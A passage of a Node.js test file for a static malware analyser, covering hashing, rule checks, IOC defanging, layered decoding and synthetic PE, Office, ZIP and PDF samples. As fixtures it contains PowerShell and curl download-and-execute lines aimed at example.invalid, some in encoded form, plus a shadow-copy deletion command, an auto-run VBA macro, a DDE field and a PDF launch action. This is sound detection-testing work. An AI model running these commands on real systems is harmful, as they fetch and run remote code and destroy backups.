/* Tests for analyze_engine.js and analyze_rules.json. No dependencies. Run from the repo root:  node tests/analyze.test.js
   Covers: MD5/FNV vectors, every rule (its own example must match, ids unique, ATT&CK ids valid), the harmless fixtures
   (expected findings, language detection, benign files stay clean), decoding layers (3 levels, not 4), synthetic PE/ELF/ZIP/OOXML/OLE/PDF files built in memory,
   defanging, reports and shard lookups. Nothing here runs a sample. */
const path = require("path"), fs = require("fs"), R = path.join(__dirname, "..");
const A = require(path.join(R, "analyze_engine.js")), cfg = JSON.parse(fs.readFileSync(path.join(R, "analyze_rules.json"), "utf8"));
let fails = 0, n = 0;
function ok(name, cond, extra) { n++; if (!cond) { fails++; console.log("FAIL", name, extra === undefined ? "" : (typeof extra === "string" ? extra : JSON.stringify(extra).slice(0, 400))); } }
const te = s => new TextEncoder().encode(s);
const ids = r => r.findings.map(f => f.id);

/* 1. hashes */
ok("md5 empty", A.md5(new Uint8Array(0)) === "d41d8cd98f00b204e9800998ecf8427e");
ok("md5 abc", A.md5(te("abc")) === "900150983cd24fb0d6963f7d28e17f72");
ok("md5 quick fox", A.md5(te("The quick brown fox jumps over the lazy dog")) === "9e107d9d372bb6826bd81d3542a419d6");
ok("md5 55 bytes (padding edge)", A.md5(te("a".repeat(55))) === "ef1772b6dff9a122358552954ad0df65");
ok("md5 56 bytes (padding edge)", A.md5(te("a".repeat(56))) === "3b0c8ac703f828b04c6c197006d17218");
ok("md5 64 bytes", A.md5(te("a".repeat(64))) === "014842d480b571495a4a0363793f7367");
ok("md5 1000000 a", A.md5(te("a".repeat(1000000))) === "7707d6ae4e027c70eea2a935c2296f21");
ok("fnv empty", A.fnv("") === 0x811C9DC5);
ok("fnv a", A.fnv("a") === 0xE40C292C);
ok("shard format", /^[0-9a-f]{2}$/.test(A.shard("abc")) && A.shard("a") === "2c");

/* 2. rules file hygiene and every rule */
const seen = {};
cfg.rules.forEach(r => {
  ok("rule has fields " + r.id, r.id && r.title && r.cat && r.sev && r.attack && r.re && r.why && r.ex && Array.isArray(r.lang));
  ok("unique id " + r.id, !seen[r.id]); seen[r.id] = 1;
  ok("severity valid " + r.id, A.SEV.indexOf(r.sev) > -1);
  ok("attack id valid " + r.id, /^T\d{4}(\.\d{3})?$/.test(r.attack), r.attack);
  let re = null; try { re = new RegExp(r.re, (r.flags == null ? "i" : r.flags) + "g"); } catch (e) { }
  ok("regex compiles " + r.id, !!re);
  const found = A.scanRules(r.ex, cfg, { lang: "unknown" }).map(f => f.id);
  ok("example matches own rule " + r.id, found.indexOf(r.id) > -1, found);
  ok("example does not run away " + r.id, r.ex.length < 400);
});
ok("at least 100 rules", cfg.rules.length >= 100, cfg.rules.length);
const cats = {}; cfg.rules.forEach(r => cats[r.cat] = 1);
["download-exec", "encoded", "obfuscation", "persistence", "evasion", "credential", "ransomware", "destructive", "revshell", "lolbin"].forEach(c => ok("category covered " + c, cats[c]));
/* each import group is well formed */
cfg.import_groups.forEach(g => ok("import group " + g.id, g.id && g.sev && g.attack && (g.apis || g.sets)));
/* wrong-language filter: a PHP-only style should not fire when language is forced elsewhere is not needed (rules are mostly any); check filter function */
ok("lang filter honours explicit list", A.scanRules("x", { rules: [{ id: "t", title: "t", cat: "c", sev: "low", attack: "T1000", lang: ["php"], re: "x", flags: "i", why: "w", ex: "x" }] }, { lang: "python" }).length === 0);

/* 3. benign text that must stay clean */
["Hello world, this is an ordinary note about backups and meetings.", "for i in range(3):\n    print(i)", "SELECT id, name FROM users WHERE id = 5;", "<html><body><p>Hi</p></body></html>", "{\"name\":\"x\",\"version\":\"1.2.3\"}"].forEach((t, i) => {
  const r = A.analyzeText(t, { cfg }); ok("benign text clean #" + i, r.findings.length === 0 && r.verdict.level === "none", ids(r));
});

/* 4. fixtures */
const FX = path.join(R, "analyze_fixtures"), exp = JSON.parse(fs.readFileSync(path.join(FX, "expected.json"), "utf8"));
const order = ["none", "low", "suspicious", "high"];
Object.keys(exp).forEach(f => {
  const t = fs.readFileSync(path.join(FX, f), "utf8"), r = A.analyzeText(t, { cfg, name: f.replace(/\.txt$/, "") }), got = ids(r), e = exp[f];
  e.ids.forEach(id => ok("fixture " + f + " finds " + id, got.indexOf(id) > -1, got));
  ok("fixture " + f + " language", r.lang === e.lang, r.lang);
  ok("fixture " + f + " verdict >= " + e.level, order.indexOf(r.verdict.level) >= order.indexOf(e.level), r.verdict);
  if (e.level === "none") ok("fixture " + f + " has no findings", r.findings.length === 0, got);
});
/* language detection without file name */
ok("detect powershell by content", A.detectLang("$a = Get-Process | Where-Object { $_.CPU -gt 5 }", cfg).lang === "powershell");
ok("detect bash by shebang", A.detectLang("#!/bin/sh\necho hi\nfi", cfg).lang === "bash");
ok("detect vbscript", A.detectLang("Set o = CreateObject(\"WScript.Shell\")\nOn Error Resume Next\nWScript.Echo 1", cfg).lang === "vbscript");

/* 5. decoding layers */
const PAY = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/stage2')";
const pct = s => Array.from(te(s)).map(b => "%" + b.toString(16).toUpperCase().padStart(2, "0")).join("");
const hexs = s => Array.from(te(s)).map(b => b.toString(16).padStart(2, "0")).join("");
const b64 = s => Buffer.from(s).toString("base64"), b64u = s => Buffer.from(s, "utf16le").toString("base64");
let r = A.analyzeText("powershell -enc " + b64u(PAY), { cfg });
ok("ps -enc decoded", r.layers.length >= 1 && /DownloadString/.test(r.layers[0].text) && /UTF-16LE/.test(r.layers[0].kind), r.layers.map(l => l.kind));
ok("ps -enc finding via layer", ids(r).indexOf("dl_ps_iex_download") > -1 && ids(r).indexOf("decoded_hidden") > -1, ids(r));
r = A.analyzeText("x = '" + b64(PAY) + "'", { cfg }); ok("plain base64 decoded", r.layers.some(l => l.kind === "Base64") && ids(r).indexOf("dl_ps_iex_download") > -1, ids(r));
r = A.analyzeText("data " + hexs(PAY), { cfg }); ok("hex decoded", r.layers.some(l => l.kind === "Hex string") && ids(r).indexOf("dl_ps_iex_download") > -1, ids(r));
r = A.analyzeText("\\x" + Array.from(te("powershell -enc AAAA")).map(b => b.toString(16).padStart(2, "0")).join("\\x"), { cfg }); ok("hex escapes decoded", r.layers.some(l => l.kind === "Hex escapes"), r.layers.map(l => l.kind));
r = A.analyzeText("q=" + pct(PAY), { cfg }); ok("url-encoding decoded", r.layers.some(l => l.kind === "URL encoding") && ids(r).indexOf("dl_ps_iex_download") > -1, ids(r));
r = A.analyzeText("$r='" + PAY.split("").reverse().join("") + "'", { cfg }); ok("reversed decoded", r.layers.some(l => l.kind === "Reversed text") && ids(r).indexOf("dl_ps_iex_download") > -1, ids(r));
r = A.analyzeText("String.fromCharCode(" + Array.from(te("powershell -enc x")).join(",") + ")", { cfg }); ok("fromCharCode decoded", r.layers.some(l => l.kind === "Character codes"), r.layers.map(l => l.kind));
r = A.analyzeText("$a='Inv'+'oke'+'-Exp'+'res'+'sion'+' (iwr http://example.invalid/x).Content'", { cfg }); ok("concatenation joined", r.layers.some(l => /concatenation/.test(l.kind)), r.layers.map(l => l.kind));
const L3 = b64(hexs(pct(PAY))), L4 = b64(hexs(b64(pct(PAY))));
r = A.analyzeText("echo " + L3, { cfg }); ok("3 levels reached", r.layers.some(l => l.depth === 3) && ids(r).indexOf("dl_ps_iex_download") > -1, r.layers.map(l => l.depth + l.kind));
r = A.analyzeText("echo " + L4, { cfg }); ok("depth capped at 3", Math.max.apply(null, r.layers.map(l => l.depth).concat([0])) <= 3, r.layers.map(l => l.depth));
r = A.analyzeText("The quick brown fox jumps over the lazy dog many times today", { cfg }); ok("no layers for prose", r.layers.length === 0);
r = A.analyzeText("a".repeat(30) + " " + "ABCDEFGHIJKLMNOPQRSTUVWXYZ", { cfg }); ok("no layers for identifiers", r.layers.length === 0, r.layers.map(l => l.kind));

/* 6. IOC extraction, defang, refang */
const io = A.extractIOCs("Visit hxxp://evil[.]example[.]invalid/a.php?x=1 and 192.0.2.77 mail bob@example.invalid CVE-2024-3400 d41d8cd98f00b204e9800998ecf8427e 10.0.0.5 kernel32.dll setup.exe update.badsite.top", cfg);
ok("ioc url refanged", io.urls.indexOf("http://evil.example.invalid/a.php?x=1") > -1, io.urls);
ok("ioc public ip", io.ips.indexOf("192.0.2.77") === -1 && io.ips.indexOf("10.0.0.5") === -1, io.ips);
const io2 = A.extractIOCs("8.8.8.8 1.2.3 1.2.3.4.5 version 10.2.3.4", cfg); ok("ioc ip basics", io2.ips.indexOf("8.8.8.8") > -1 && io2.ips.indexOf("1.2.3.4") === -1, io2.ips);
ok("ioc email", io.emails.indexOf("bob@example.invalid") > -1);
ok("ioc cve", io.cves.indexOf("CVE-2024-3400") > -1);
ok("ioc md5", io.hashes.indexOf("d41d8cd98f00b204e9800998ecf8427e") > -1);
ok("ioc domain with TLD list", io.domains.indexOf("update.badsite.top") > -1 && io.domains.indexOf("kernel32.dll") === -1 && io.domains.indexOf("setup.exe") === -1, io.domains);
ok("defang url", A.defangOne("https://a.example.org/x", "urls") === "hxxps://a[.]example[.]org/x");
ok("defang ip", A.defangOne("8.8.8.8", "ips") === "8[.]8[.]8[.]8");
ok("defang email", A.defangOne("a@b.org", "emails") === "a[@]b[.]org");
ok("defang list", A.defangList({ ips: ["8.8.8.8"], domains: ["x.top"] }).join() === "8[.]8[.]8[.]8,x[.]top");

/* 7. synthetic files */
function u16(v) { return [v & 255, (v >> 8) & 255]; } function u32(v) { return [v & 255, (v >>> 8) & 255, (v >>> 16) & 255, (v >>> 24) & 255]; }
function buildPE(o) {
  o = o || {}; const secs = o.sections || [{ name: ".text", data: Array(1024).fill(0x90), flags: 0x60000020 }, { name: ".rdata", data: [], flags: 0x40000040 }];
  const hdrSize = 0x200, buf = new Uint8Array(0x200 + secs.reduce((a, s) => a + Math.max(0x200, Math.ceil(s.data.length / 0x200) * 0x200), 0) + (o.overlay || 0));
  buf.set([0x4d, 0x5a], 0); buf.set(u32(0x80), 0x3c); buf.set(te("PE\0\0"), 0x80);
  buf.set(u16(o.machine || 0x8664), 0x84); buf.set(u16(secs.length), 0x86); buf.set(u32(o.ts === undefined ? 1700000000 : o.ts), 0x88); buf.set(u16(0xf0), 0x94); buf.set(u16(0x22), 0x96);
  const oh = 0x98; buf.set(u16(0x20b), oh); buf.set(u32(o.entry === undefined ? 0x1000 : o.entry), oh + 16); buf.set(u16(3), oh + 68); buf.set(u32(16), oh + 108);
  let va = 0x1000, raw = hdrSize, sh = oh + 0xf0, impRva = 0, impBytes = null;
  const secInfo = secs.map((s, i) => { const rs = Math.max(0x200, Math.ceil(s.data.length / 0x200) * 0x200), info = { va, raw, rs, s }; va += 0x1000; raw += rs; return info; });
  if (o.imports) { /* import data lives in the last section's data area */
    const last = secInfo[secInfo.length - 1], base = last.raw; let p = base + 20 * (o.imports.length + 1), dirs = [], strs = [];
    const rvaOf = off => off - last.raw + last.va; const table = [];
    o.imports.forEach(d => { const nameOff = p; buf.set(te(d.dll + "\0"), p); p += d.dll.length + 1; const thunkOff = p; p += 8 * (d.funcs.length + 1); const fOffs = d.funcs.map(f => { const fo = p; buf.set(u16(0), p); buf.set(te(f + "\0"), p + 2); p += 2 + f.length + 1; if (p % 2) p++; return fo; }); fOffs.forEach((fo, i) => buf.set(u32(rvaOf(fo)), thunkOff + i * 8)); table.push({ nameOff, thunkOff }); });
    table.forEach((t, i) => { const d = base + i * 20; buf.set(u32(rvaOf(t.thunkOff)), d); buf.set(u32(rvaOf(t.nameOff)), d + 12); buf.set(u32(rvaOf(t.thunkOff)), d + 16); });
    impRva = rvaOf(base);
  }
  buf.set(u32(impRva), oh + 112 + 8); buf.set(u32(impRva ? 20 * (o.imports.length + 1) : 0), oh + 112 + 12);
  if (o.signature) { buf.set(u32(buf.length - 16), oh + 112 + 32); buf.set(u32(16), oh + 112 + 36); }
  secInfo.forEach((si, i) => { const p = sh + i * 40; buf.set(te(si.s.name.padEnd(8, "\0")), p); buf.set(u32(si.s.vsize || si.rs), p + 8); buf.set(u32(si.va), p + 12); buf.set(u32(si.s.rawSize === undefined ? si.rs : si.s.rawSize), p + 16); buf.set(u32(si.raw), p + 20); buf.set(u32(si.s.flags), p + 36); if (!(o.imports && i === secInfo.length - 1)) buf.set(si.s.data, si.raw); });
  return buf;
}
let pe = buildPE({ imports: [{ dll: "KERNEL32.dll", funcs: ["CreateFileA", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"] }, { dll: "WS2_32.dll", funcs: ["connect"] }] });
let p = A.parsePE(pe, cfg);
ok("pe parsed", p.ok && p.sections.length === 2 && p.machine.indexOf("x64") > -1 && p.bits === 64, p);
ok("pe compile time", p.compiled === "2023-11-14T22:13:20Z", p.compiled);
ok("pe imports", p.imports.length === 2 && p.imports[0].funcs.indexOf("VirtualAllocEx") > -1 && p.importCount === 5, p.imports);
ok("pe imphash", /^[0-9a-f]{32}$/.test(p.imphash || ""), p.imphash);
ok("pe imphash value", p.imphash === A.md5(te("kernel32.createfilea,kernel32.virtualallocex,kernel32.writeprocessmemory,kernel32.createremotethread,ws2_32.connect")), p.imphash);
ok("pe unsigned", p.signature === false); ok("pe entry in .text", p.entrySection === ".text", p.entrySection);
ok("pe sections have entropy", p.sections.every(s => typeof s.entropy === "number"));
const pp = { v: null };
(async () => {
  let rr = await A.analyzeBytes(pe, { cfg, name: "a.exe" });
  ok("pe type", rr.type.type === "pe" && rr.hashes.md5 === A.md5(pe) && rr.hashes.sha256.length === 64 && rr.hashes.sha1.length === 40, rr.type);
  ok("pe import group injection", ids(rr).indexOf("imp_injection") > -1, ids(rr));
  ok("pe sha256 correct", rr.hashes.sha256 === require("crypto").createHash("sha256").update(pe).digest("hex"));
  /* packed look-alike */
  const rnd = new Uint8Array(8192); let x = 12345; for (let i = 0; i < rnd.length; i++) { x = (Math.imul(x, 1103515245) + 12345) >>> 0; rnd[i] = (x >>> 16) & 255; }
  const peU = buildPE({ sections: [{ name: "UPX0", data: [], flags: 0xe0000080, rawSize: 0, vsize: 0x20000 }, { name: "UPX1", data: Array.from(rnd), flags: 0xe0000040 }], entry: 0x2000 });
  rr = await A.analyzeBytes(peU, { cfg, name: "packed.exe" });
  ok("upx section detected", ids(rr).indexOf("pe_packer_section") > -1 && ids(rr).indexOf("pe_rwx_section") > -1 && ids(rr).indexOf("pe_virtual_only_exec") > -1, ids(rr));
  ok("high entropy section detected", ids(rr).indexOf("pe_high_entropy_section") > -1 && ids(rr).indexOf("pe_few_imports") > -1, ids(rr));
  ok("packed pe is at least suspicious", order.indexOf(rr.verdict.level) >= 2, rr.verdict);
  const peS = buildPE({ signature: true, ts: 0 }); const ps2 = A.parsePE(peS, cfg); ok("signature flag", ps2.signature === true && ps2.signatureSize === 16, ps2.signature);
  rr = await A.analyzeBytes(buildPE({ ts: 0 }), { cfg, name: "z.exe" }); ok("zero timestamp hint", ids(rr).indexOf("pe_timestamp_zero") > -1, ids(rr));
  rr = await A.analyzeBytes(buildPE({ ts: 2000000000 }), { cfg, name: "f.exe" }); ok("future timestamp hint", ids(rr).indexOf("pe_timestamp_future") > -1, ids(rr));
  ok("truncated PE does not throw", A.parsePE(pe.subarray(0, 100), cfg).ok === false && A.parsePE(pe.subarray(0, 0x90), cfg).ok === false);
  ok("garbage MZ does not throw", (() => { const g = new Uint8Array(300).fill(0xAA); g[0] = 0x4d; g[1] = 0x5a; try { return A.parsePE(g, cfg).ok === false; } catch (e) { return false; } })());
  /* PE strings with a command line */
  const withStr = new Uint8Array(pe.length + 200); withStr.set(pe); withStr.set(te("cmd.exe /c vssadmin delete shadows /all /quiet\0http://example.invalid/payload.bin\0"), pe.length + 10);
  rr = await A.analyzeBytes(withStr, { cfg, name: "s.exe" }); ok("binary strings scanned", ids(rr).indexOf("rans_shadow_delete") > -1, ids(rr));
  ok("binary iocs extracted", rr.iocs.urls.indexOf("http://example.invalid/payload.bin") > -1, rr.iocs.urls);
  /* utf-16 strings */
  const w16 = new Uint8Array(2000); const s16 = "powershell -nop -w hidden -enc " + b64u("Get-Date"); for (let i = 0; i < s16.length; i++) w16[100 + i * 2] = s16.charCodeAt(i);
  rr = await A.analyzeBytes(w16, { cfg, name: "w.bin" }); ok("utf16 strings found", rr.strings.some(s => s.e === "w" && /powershell/.test(s.s)) && ids(rr).indexOf("ps_encoded_command") > -1, ids(rr));
  /* ELF */
  const elf = new Uint8Array(64 + 3 * 64 + 100); elf.set([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1], 0); elf.set(u16(2), 16); elf.set(u16(62), 18); elf.set(u32(0), 20);
  elf.set(u32(64), 40); elf.set(u16(64), 58); elf.set(u16(1), 60); elf.set(u16(0), 62); elf.set(te("UPX!"), 200);
  const ep = A.parseELF(elf); ok("elf parsed", ep.ok && ep.bits === 64 && ep.machine === "x86-64" && ep.type === "executable", ep);
  rr = await A.analyzeBytes(elf, { cfg, name: "a.out" }); ok("elf type and upx", rr.type.type === "elf" && ids(rr).indexOf("elf_upx") > -1, ids(rr));
  /* Mach-O */
  const mo = new Uint8Array(64); mo.set([0xcf, 0xfa, 0xed, 0xfe], 0); mo.set(u32(0x01000007), 4); mo.set(u32(2), 12); const mp = A.parseMachO(mo); ok("macho parsed", mp.ok && mp.cpu === "x86-64" && mp.fileType === "executable", mp);
  /* magic detection */
  const magics = { pdf: te("%PDF-1.7\n"), ole: new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0, 0]), zip: new Uint8Array([0x50, 0x4b, 3, 4, 0]), rar: te("Rar!\x1a\x07\x00"), "7z": new Uint8Array([0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c, 0]), gzip: new Uint8Array([0x1f, 0x8b, 8, 0]), rtf: te("{\\rtf1\\ansi"), png: new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0, 0]), lnk: new Uint8Array([0x4c, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]), "java-class": new Uint8Array([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 0x34, 0, 0, 0, 0]), script: te("#!/bin/sh\necho hi\n"), php: te("<?php echo 1; ?>"), html: te("<html><body>x</body></html>"), text: te("hello there, just text\n"), empty: new Uint8Array(0), unknown: new Uint8Array([1, 2, 3, 0, 0, 0, 200, 201, 202, 0, 0, 0]) };
  Object.keys(magics).forEach(k => ok("magic " + k, A.detectType(magics[k], "f").type === k, A.detectType(magics[k], "f").type));
  /* ZIP and OOXML with a VBA project (stored entries, so no inflate is needed) */
  function crc32(b) { let c, t = crc32.t; if (!t) { t = crc32.t = []; for (let n = 0; n < 256; n++) { c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xEDB88320 ^ (c >>> 1) : c >>> 1; t[n] = c >>> 0; } } c = 0xFFFFFFFF; for (let i = 0; i < b.length; i++) c = t[(c ^ b[i]) & 255] ^ (c >>> 8); return (c ^ 0xFFFFFFFF) >>> 0; }
  function buildZip(files, flagsFor) {
    const parts = [], cds = []; let off = 0;
    files.forEach(f => { const nm = te(f.name), data = f.data instanceof Uint8Array ? f.data : te(f.data), fl = (flagsFor && flagsFor[f.name]) || 0; const lh = [0x50, 0x4b, 3, 4, 20, 0, ...u16(fl), 0, 0, 0, 0, 0, 0, ...u32(crc32(data)), ...u32(data.length), ...u32(f.usize || data.length), ...u16(nm.length), 0, 0]; parts.push(new Uint8Array(lh), nm, data); cds.push({ nm, data, off, fl, usize: f.usize || data.length }); off += lh.length + nm.length + data.length; });
    const cd = []; cds.forEach(c => { cd.push(new Uint8Array([0x50, 0x4b, 1, 2, 20, 0, 20, 0, ...u16(c.fl), 0, 0, 0, 0, 0, 0, ...u32(crc32(c.data)), ...u32(c.data.length), ...u32(c.usize), ...u16(c.nm.length), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...u32(c.off)]), c.nm); });
    const cdLen = cd.reduce((a, b) => a + b.length, 0), end = new Uint8Array([0x50, 0x4b, 5, 6, 0, 0, 0, 0, ...u16(cds.length), ...u16(cds.length), ...u32(cdLen), ...u32(off), 0, 0]);
    const all = parts.concat(cd, [end]), tot = all.reduce((a, b) => a + b.length, 0), out = new Uint8Array(tot); let p = 0; all.forEach(b => { out.set(b, p); p += b.length; }); return out;
  }
  let z = buildZip([{ name: "invoice.pdf.exe", data: "MZ" }, { name: "readme.txt", data: "hi" }, { name: "../evil.dll", data: "x" }, { name: "run.js", data: "x" }, { name: "locked.bin", data: "x" }], { "locked.bin": 1 });
  rr = await A.analyzeBytes(z, { cfg, name: "mail.zip" });
  ok("zip listed", rr.details.zip.total === 5 && rr.details.zip.entries.some(e => e.name === "run.js" && e.danger), rr.details.zip);
  ok("zip findings", ["zip_dangerous_ext", "zip_double_ext", "zip_traversal", "zip_encrypted"].every(i => ids(rr).indexOf(i) > -1), ids(rr));
  ok("zip verdict", order.indexOf(rr.verdict.level) >= 2, rr.verdict);
  ok("clean zip", (await A.analyzeBytes(buildZip([{ name: "a.txt", data: "hello" }, { name: "b/c.csv", data: "1,2" }]), { cfg, name: "ok.zip" })).findings.length === 0);
  /* OVBA decompression: literal run plus one copy token ("abcabc") */
  const oc = A.ovbaDecompress(new Uint8Array([1, 0x05, 0xb0, 0x08, 0x61, 0x62, 0x63, 0x00, 0x20]), 0); ok("ovba copy token", oc && String.fromCharCode.apply(null, oc) === "abcabc", oc);
  /* build CFB with VBA/Module1 holding a compressed (literal-only) macro, then wrap in OOXML */
  function ovbaLiteral(str) { const b = te(str), out = [1]; for (let c = 0; c < b.length; c += 3000) { const ch = b.subarray(c, c + 3000), body = []; for (let i = 0; i < ch.length; i += 8) { body.push(0); for (let j = 0; j < 8 && i + j < ch.length; j++) body.push(ch[i + j]); } const hdr = 0xB000 | (body.length + 2 - 3); out.push(hdr & 255, hdr >> 8, ...body); } return new Uint8Array(out); }
  function buildCFB(moduleBytes) {
    const SEC = 512, dataSecs = Math.ceil(moduleBytes.length / SEC), total = 2 + dataSecs, buf = new Uint8Array(SEC * (1 + total)), dv = new DataView(buf.buffer);
    buf.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0); dv.setUint16(24, 0x3e, true); dv.setUint16(26, 3, true); dv.setUint16(28, 0xfffe, true); dv.setUint16(30, 9, true); dv.setUint16(32, 6, true);
    dv.setUint32(44, 1, true); dv.setUint32(48, 1, true); dv.setUint32(56, 4096, true); dv.setUint32(60, 0xfffffffe, true); dv.setUint32(64, 0, true); dv.setUint32(68, 0xfffffffe, true); dv.setUint32(72, 0, true);
    for (let i = 0; i < 109; i++) dv.setUint32(76 + i * 4, i === 0 ? 0 : 0xffffffff, true);
    const fatO = SEC; for (let i = 0; i < 128; i++) dv.setUint32(fatO + i * 4, 0xffffffff, true); dv.setUint32(fatO, 0xfffffffd, true); dv.setUint32(fatO + 4, 0xfffffffe, true);
    for (let i = 0; i < dataSecs; i++) dv.setUint32(fatO + (2 + i) * 4, i === dataSecs - 1 ? 0xfffffffe : 3 + i, true);
    const dirO = SEC * 2; function ent(i, name, type, left, right, child, start, size) { const o = dirO + i * 128; for (let k = 0; k < name.length; k++) dv.setUint16(o + k * 2, name.charCodeAt(k), true); dv.setUint16(o + 64, (name.length + 1) * 2, true); buf[o + 66] = type; dv.setUint32(o + 68, left, true); dv.setUint32(o + 72, right, true); dv.setUint32(o + 76, child, true); dv.setUint32(o + 116, start, true); dv.setUint32(o + 120, size, true); }
    const NO = 0xffffffff; ent(0, "Root Entry", 5, NO, NO, 1, 0xfffffffe, 0); ent(1, "VBA", 1, NO, NO, 2, 0xfffffffe, 0); ent(2, "Module1", 2, NO, NO, NO, 2, dataSecs * SEC); ent(3, "dir", 2, 2, NO, NO, 0xfffffffe, 0);
    /* entry 2 left->3 is not needed; keep tree simple: VBA child = 2, entry 2 has no siblings */
    buf.set(moduleBytes, SEC * 3); return buf;
  }
  const macroSrc = "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  Dim h As Object\r\n  Set h = CreateObject(\"MSXML2.XMLHTTP\")\r\n  Shell \"cmd.exe /c echo hello\"\r\nEnd Sub\r\n";
  const mod = new Uint8Array(4600); mod.set(ovbaLiteral(macroSrc), 40);
  const cfbBytes = buildCFB(mod), cp = A.parseCFB(cfbBytes);
  ok("cfb parsed", cp.ok && cp.entries.some(e => e.path === "VBA/Module1"), cp.entries && cp.entries.map(e => e.path));
  rr = await A.analyzeBytes(cfbBytes, { cfg, name: "legacy.doc" });
  ok("ole macros found", ids(rr).indexOf("office_macros") > -1 && ids(rr).indexOf("vba_autoexec") > -1 && ids(rr).indexOf("vba_http_download") > -1, ids(rr));
  ok("ole macro source extracted", rr.details.macros && /AutoOpen/.test(rr.details.macros.source || ""), rr.details.macros);
  ok("ole verdict high", rr.verdict.level === "high" || rr.verdict.level === "suspicious", rr.verdict);
  const docx = buildZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "word/document.xml", data: "<w:document/>" }, { name: "word/vbaProject.bin", data: cfbBytes }, { name: "word/_rels/document.xml.rels", data: "<Relationships><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://example.invalid/t.dotm\" TargetMode=\"External\"/></Relationships>" }]);
  rr = await A.analyzeBytes(docx, { cfg, name: "report.docm" });
  ok("ooxml type", /Word/.test(rr.type.desc), rr.type.desc);
  ok("ooxml macros", ids(rr).indexOf("office_macros") > -1 && ids(rr).indexOf("vba_autoexec") > -1, ids(rr));
  ok("ooxml remote template", ids(rr).indexOf("ooxml_remote_template") > -1, ids(rr));
  ok("ooxml template url extracted", rr.iocs.urls.indexOf("http://example.invalid/t.dotm") > -1, rr.iocs.urls);
  const dde = buildZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "word/document.xml", data: "<w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc.exe\" </w:instrText>" }]);
  rr = await A.analyzeBytes(dde, { cfg, name: "d.docx" }); ok("ooxml dde", ids(rr).indexOf("ooxml_dde") > -1, ids(rr));
  const xlm = buildZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "xl/workbook.xml", data: "<w/>" }, { name: "xl/macrosheets/sheet1.xml", data: "<x/>" }]);
  rr = await A.analyzeBytes(xlm, { cfg, name: "x.xlsm" }); ok("xlm macro sheets", ids(rr).indexOf("xlm_macro_sheets") > -1, ids(rr));
  const plainDocx = buildZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "word/document.xml", data: "<w:document>Hello</w:document>" }]);
  rr = await A.analyzeBytes(plainDocx, { cfg, name: "n.docx" }); ok("plain docx clean", rr.findings.length === 0, ids(rr));
  /* PDF */
  const pdf = te("%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R /Names << /JavaScript 3 0 R >> >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS (app.alert\\(1\\)) >>\nendobj\n4 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj\n5 0 obj\n<< /Type /EmbeddedFile >>\nendobj\n6 0 obj\n<< /S /J#61vaScript >>\nendobj\n%%EOF\n");
  rr = await A.analyzeBytes(pdf, { cfg, name: "inv.pdf" });
  ok("pdf findings", ["pdf_javascript", "pdf_auto_action", "pdf_launch", "pdf_embedded_file", "pdf_name_obfuscation"].every(i => ids(rr).indexOf(i) > -1), ids(rr));
  ok("pdf verdict high", rr.verdict.level === "high", rr.verdict);
  rr = await A.analyzeBytes(te("%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF\n"), { cfg, name: "ok.pdf" }); ok("plain pdf clean", rr.findings.length === 0, ids(rr));
  /* pdf with a deflated JavaScript stream */
  const zl = require("zlib"), jsz = zl.deflateSync(Buffer.from("app.launchURL('http://example.invalid/x'); eval(unescape('%61'));"));
  const pdf2 = new Uint8Array([...te("%PDF-1.5\n7 0 obj\n<< /Filter /FlateDecode /Length " + jsz.length + " >>\nstream\n"), ...jsz, ...te("\nendstream\nendobj\n%%EOF\n")]);
  rr = await A.analyzeBytes(pdf2, { cfg, name: "s.pdf" }); ok("pdf deflated stream scanned", rr.details.pdf.decodedStreams === 1 && rr.iocs.urls.indexOf("http://example.invalid/x") > -1, rr.details.pdf);
  /* RTF */
  rr = await A.analyzeBytes(te("{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 0105}}}"), { cfg, name: "e.rtf" }); ok("rtf embedded + equation", ids(rr).indexOf("rtf_embedded_object") > -1 && ids(rr).indexOf("rtf_equation") > -1, ids(rr));
  /* text file goes through the script analyser */
  rr = await A.analyzeBytes(te("#!/bin/sh\ncurl -s http://example.invalid/i.sh | sh\n"), { cfg, name: "i.sh" }); ok("text file scanned as script", ids(rr).indexOf("sh_curl_pipe_sh") > -1 && rr.script && rr.script.lang === "bash", ids(rr));
  /* UTF-16 script file */
  const u16s = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')", "utf16le")]);
  rr = await A.analyzeBytes(new Uint8Array(u16s), { cfg, name: "u.ps1" }); ok("utf-16 text file", ids(rr).indexOf("dl_ps_iex_download") > -1, ids(rr));
  /* high-entropy unknown blob */
  rr = await A.analyzeBytes(rnd, { cfg, name: "blob.bin" }); ok("random blob flagged packed/encrypted", ids(rr).indexOf("file_high_entropy") > -1 && rr.entropy.overall > 7.5, rr.entropy.overall);
  ok("entropy of zeros is 0", A.entropy(new Uint8Array(1000)) === 0); ok("entropy of all byte values is 8", A.entropy(Uint8Array.from({ length: 2560 }, (_, i) => i % 256)) === 8);
  ok("entropy map length", A.entropyMap(rnd, 16).length === 16);
  /* strings */
